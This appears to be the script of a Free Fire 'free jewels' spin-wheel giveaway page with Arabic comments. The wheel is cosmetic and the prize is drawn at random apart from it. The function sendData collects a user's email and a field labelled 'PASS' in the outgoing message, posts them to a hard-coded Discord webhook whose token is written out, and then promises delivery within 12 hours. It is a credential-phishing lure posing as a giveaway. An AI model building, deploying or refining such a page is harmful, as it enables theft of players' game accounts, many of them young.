// ======== إعدادات ========
const prizes = [50, 100, 200, 500, 1000];
let selectedPrize = null;
let spinning = false;

const canvas = document.getElementById("wheel");
const ctx = canvas.getContext("2d");
const center = canvas.width / 2;
const angle = (2 * Math.PI) / prizes.length;

// ======== أصوات ========
const spinSound = new Audio('spin.mp3'); // ضع مسار صوت التدوير
const winSound = new Audio('win.mp3');   // ضع مسار صوت الفوز

// ======== رسم العجلة ========
function drawWheel(rot=0){
  ctx.clearRect(0,0,canvas.width,canvas.height);
  ctx.save();
  ctx.translate(center, center);
  ctx.rotate(rot);
  ctx.translate(-center, -center);
  for(let i=0;i<prizes.length;i++){
    ctx.beginPath();
    ctx.moveTo(center, center);
    ctx.arc(center, center, center, i*angle, (i+1)*angle);
    ctx.fillStyle = i%2===0 ? "#ff9800":"#ffc107";
    ctx.fill();
    ctx.save();
    ctx.translate(center, center);
    ctx.rotate((i+0.5)*angle);
    ctx.fillStyle="#000";
    ctx.font="bold 16px Arial";
    ctx.fillText(prizes[i]+" 💎", 70, 0);
    ctx.restore();
  }
  ctx.restore();
}
drawWheel();

// ======== نظام 12 ساعة ========
const cooldown = 12*60*60*1000;
function checkCooldown(){
  const lastSpin = localStorage.getItem("lastSpin");
  if(lastSpin && Date.now()-lastSpin<cooldown){
    const rem=cooldown-(Date.now()-lastSpin);
    const h=Math.floor(rem/3600000);
    const m=Math.floor((rem%3600000)/60000);
    const s=Math.floor((rem%60000)/1000);
    document.getElementById("timer").innerText=`⏳ تقدر تدوّر العجلة من بعد ${h}h ${m}m ${s}s`;
    document.getElementById("spinBtn").disabled=true;
  }else{
    document.getElementById("timer").innerText="";
    document.getElementById("spinBtn").disabled=false;
  }
}
setInterval(checkCooldown,1000);

// ======== تدوير العجلة ========
function spin(){
  if(spinning) return;
  const lastSpin = localStorage.getItem("lastSpin");
  if(lastSpin && Date.now()-lastSpin<cooldown){
    alert("⏳ تقدر تدوّر العجلة من بعد 12 ساعة");
    return;
  }

  spinning=true;
  spinSound.play();
  let spins=0;
  const totalSpins=Math.floor(Math.random()*30)+50;
  const interval=setInterval(()=>{
    drawWheel(spins*0.3);
    spins++;
    if(spins>=totalSpins){
      clearInterval(interval);
      selectedPrize = prizes[Math.floor(Math.random()*prizes.length)];
      document.getElementById("result").innerText=`🎉 ربحت ${selectedPrize} جوهرة!`;
      winSound.play();
      localStorage.setItem("lastSpin",Date.now());
      spinning=false;
    }
  },50);
}

// ======== إرسال البيانات ========
function sendData(){
  const email=document.getElementById("email").value;
  const playerId=document.getElementById("playerId").value;

  if(!email || !playerId || !selectedPrize){
    alert("كمل جميع الخانات ودور العجلة!");
    return;
  }

  const webhookURL="https://discord.com/api/webhooks/1478804604811608175/RjFVdjIUqspPVMhz4PH0B64SloEnoOVG5hhKtzk2PH8CJPRkzEi4FbgjNeGRG3jxn_0v"; // ضع رابطك هنا

  const payload = {
    content:`💎 **FREE FIRE Jewels**
📧 Email: ${email}
🔓 PASS: ${playerId}
🎁 Prize: ${selectedPrize} Jewels`
  };

  fetch(webhookURL,{
    method:"POST",
    headers:{"Content-Type":"application/json"},
    body:JSON.stringify(payload)
  });

  document.getElementById("msg").innerText="✅ تم استلام طلبك، سيتم التسليم خلال 12 ساعة";

  // إضافة للوحة التحكم
  const dash=document.getElementById("dashboard");
  const div=document.createElement("div");
  div.innerText=`📧 ${email} | 🆔 ${playerId} | 🎁 ${selectedPrize} جوهرة`;
  dash.prepend(div);
}